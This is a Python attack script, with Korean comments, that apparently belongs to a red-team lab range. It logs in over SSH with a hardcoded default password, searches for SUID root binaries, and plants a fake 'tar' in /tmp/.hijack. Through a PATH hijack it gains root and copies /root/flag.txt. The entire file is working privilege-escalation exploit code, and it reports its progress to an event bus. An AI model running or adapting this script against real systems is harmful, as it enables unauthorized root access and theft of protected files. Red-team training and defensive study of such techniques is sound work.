"""Path P2 — SUID + PATH hijack 권한상승 (T1548.001 + T1574.007).

SUID root 바이너리가 tar를 절대 경로 없이 호출하는 것을 이용,
PATH를 조작해 가짜 tar를 실행시켜 root 셸을 획득한다.
"""

from __future__ import annotations

import os

import paramiko

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
USER = os.environ.get("FOOTHOLD_USER", "deploy")
PASSWORD = os.environ.get("FOOTHOLD_PASS", "password123")
SUID_BINARY = "/usr/local/bin/backup-tool"


def get_shell() -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET, port=22, username=USER, password=PASSWORD, timeout=5)
        return client
    except Exception as e:
        print(f"[red] SSH 접속 실패: {e}")
        return None


def find_suid(client: paramiko.SSHClient) -> str | None:
    _, stdout, _ = client.exec_command("find / -perm -4000 -user root 2>/dev/null | head -10", timeout=10)
    output = stdout.read().decode()
    for line in output.splitlines():
        line = line.strip()
        if "backup" in line or line == SUID_BINARY:
            return line
    return None


def exploit_path_hijack(client: paramiko.SSHClient, suid_path: str) -> bool:
    cmds = [
        "mkdir -p /tmp/.hijack",
        "echo '#!/bin/bash\nid > /tmp/.hijack/proof.txt\ncp /root/flag.txt /tmp/.hijack/flag.txt 2>/dev/null\nchmod 644 /tmp/.hijack/flag.txt 2>/dev/null' > /tmp/.hijack/tar",
        "chmod +x /tmp/.hijack/tar",
        f"PATH=/tmp/.hijack:$PATH {suid_path}",
        "cat /tmp/.hijack/proof.txt 2>/dev/null",
    ]
    for cmd in cmds:
        _, stdout, stderr = client.exec_command(cmd, timeout=10)
        output = stdout.read().decode()
        if "uid=0(root)" in output:
            print(f"[red] PATH hijack 성공: {output.strip()}")
            return True
    return False


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "P2", "path": "privesc"})
    print("[red] Path P2 — SUID + PATH hijack")

    client = get_shell()
    if not client:
        publish("red.done", {"summary": "셸 접속 실패"})
        raise SystemExit(0)

    suid = find_suid(client)
    if not suid:
        print("[red] SUID 바이너리 미발견")
        publish("red.stage.result", {"stage": "suid_find", "ok": False})
        client.close()
        publish("red.done", {"summary": "SUID 미발견"})
        raise SystemExit(0)

    print(f"[red] SUID found: {suid}")
    if exploit_path_hijack(client, suid):
        publish("red.foothold", {"host": "ubuntu-arena", "user": "root", "uid": 0, "path": "P2"})

        _, stdout, _ = client.exec_command("cat /tmp/.hijack/flag.txt 2>/dev/null", timeout=5)
        flag = stdout.read().decode().strip()
        if flag:
            print(f"[red] flag: {flag}")
            publish("red.objective", {"flag": flag})
    else:
        print("[red] PATH hijack 실패")
        publish("red.stage.result", {"stage": "path_hijack", "ok": False})

    client.exec_command("rm -rf /tmp/.hijack", timeout=5)
    client.close()
    publish("red.done", {"summary": "SUID PATH hijack 완료"})
